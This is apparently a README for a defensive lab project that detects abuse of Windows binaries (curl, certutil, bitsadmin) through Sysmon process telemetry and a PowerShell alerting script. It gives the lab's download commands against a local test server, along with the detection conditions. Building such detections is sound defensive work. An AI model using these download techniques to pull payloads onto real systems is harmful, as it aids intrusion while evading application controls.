# Windows LOLBin Abuse Detection Lab

A hands-on endpoint detection project designed to simulate real-world SOC detection workflows using Sysmon telemetry and PowerShell-based detection logic.

The lab demonstrates how attackers can abuse legitimate Windows utilities (Living-off-the-Land Binaries) to download external payloads and how such behavior can be detected through command-line telemetry analysis.

---

## Overview

This project focuses on detecting suspicious use of Windows system binaries commonly abused by attackers, including:

- curl.exe
- certutil.exe
- bitsadmin.exe

These tools allow attackers to retrieve remote files without introducing new malware binaries, making them useful for evading traditional application control defenses.

The detection pipeline analyzes Sysmon Process Creation events and identifies suspicious command-line patterns indicative of payload retrieval activity.

---

## Key Features

- Endpoint telemetry monitoring using Sysmon
- Detection of Living-off-the-Land Binary abuse
- Command-line behavioral analysis
- Parent process validation
- Alert generation and logging
- SOC-style incident documentation

---

## Architecture

### Detection Pipeline



## Lab Environment

The detection system was implemented in a virtual lab environment designed to simulate a basic endpoint monitoring workflow.

The lab consists of the following components:

Windows 11 endpoint acting as the telemetry source

Ubuntu HTTP server hosting test files used during attack simulation

Host workstation used for investigation and script execution

The Windows endpoint runs Sysmon, which generates detailed process telemetry used by the detection script.

## Attack Simulation

To simulate adversarial behavior, a legitimate Windows binary was used to retrieve a file from a remote server.

This technique mimics how attackers abuse Living-off-the-Land Binaries (LOLBins) to download payloads without introducing external malware.

Example command used during testing:

curl.exe http://192.168.180.130/test.txt -o downloaded3.txt

Other LOLBins capable of similar activity include:

certutil.exe -urlcache -split -f http://192.168.180.130/test.txt payload.txt
bitsadmin /transfer job http://192.168.180.130/test.txt payload.txt

These commands demonstrate how legitimate system utilities can be abused to retrieve remote files.

## Telemetry Observed

The activity was captured using Sysmon Event ID 1 (Process Creation).

Key telemetry fields used during investigation include:

Image
ParentImage
CommandLine
User
IntegrityLevel

Example observation from the Sysmon log:

Image: C:\Windows\System32\curl.exe

ParentImage: C:\Windows\System32\cmd.exe

CommandLine: curl.exe http://192.168.180.130/test.txt -o downloaded3.txt

IntegrityLevel: Medium

These fields provide sufficient context to detect suspicious command-line behavior.

![Sysmon Event](screenshots/sysmon_event.png)

## Detection Logic

The detection mechanism focuses on identifying suspicious command-line usage of known LOLBins.

The detection rule checks for the following conditions:

Process name matches known LOLBins such as curl.exe, certutil.exe, or bitsadmin.exe

CommandLine contains indicators of external resource retrieval

Parent process is an interactive shell such as cmd.exe or powershell.exe

Execution occurs under user context

When these conditions are met, the detection script generates a security alert.

## Detection Script

The detection logic is implemented using a PowerShell script.

Script location:

detection-script/lolbin_detection.ps1

The script performs the following operations:

Reads Sysmon Process Creation events

Parses event XML data

Extracts relevant telemetry fields

Applies detection conditions

Generates a security alert

Writes the alert to a persistent log file

This approach demonstrates how endpoint telemetry can be used to build simple detection pipelines.

![Detection Script](screenshots/detection_script_alert.png)
## Alert Output

When suspicious activity is detected, an alert is generated and written to a log file.

Alert log location:

lolbin_alerts.log

Example alert entry:

2026-03-05 21:14:22 ALERT: Suspicious LOLBin download detected
Process: curl.exe
Parent: cmd.exe
CommandLine: curl.exe http://192.168.180.130/test.txt -o downloaded3.txt
![Alert Log](screenshots/alert_log.png)
This allows analysts to quickly identify suspicious command execution.

## MITRE ATT&CK Mapping

The observed activity corresponds to the following MITRE ATT&CK techniques:

T1105 – Ingress Tool Transfer

T1218 – Signed Binary Proxy Execution

These techniques describe how attackers abuse legitimate Windows binaries to retrieve external payloads.

## Limitations

This project demonstrates a proof-of-concept detection pipeline and includes several limitations:

Detection relies only on process creation telemetry

Network-level telemetry is not analyzed

The detection script processes local logs rather than centralized SIEM data

Behavioral baselining is not implemented

Despite these limitations, the project demonstrates how command-line telemetry can be leveraged for effective threat detection.

## Repository Structure
windows-lolbin-detection/

detection-script/
    lolbin_detection.ps1

incident-report/
    lolbin_detection_case.md

screenshots/
    sysmon_event.png
    detection_script_alert.png
    alert_log.png

README.md

##
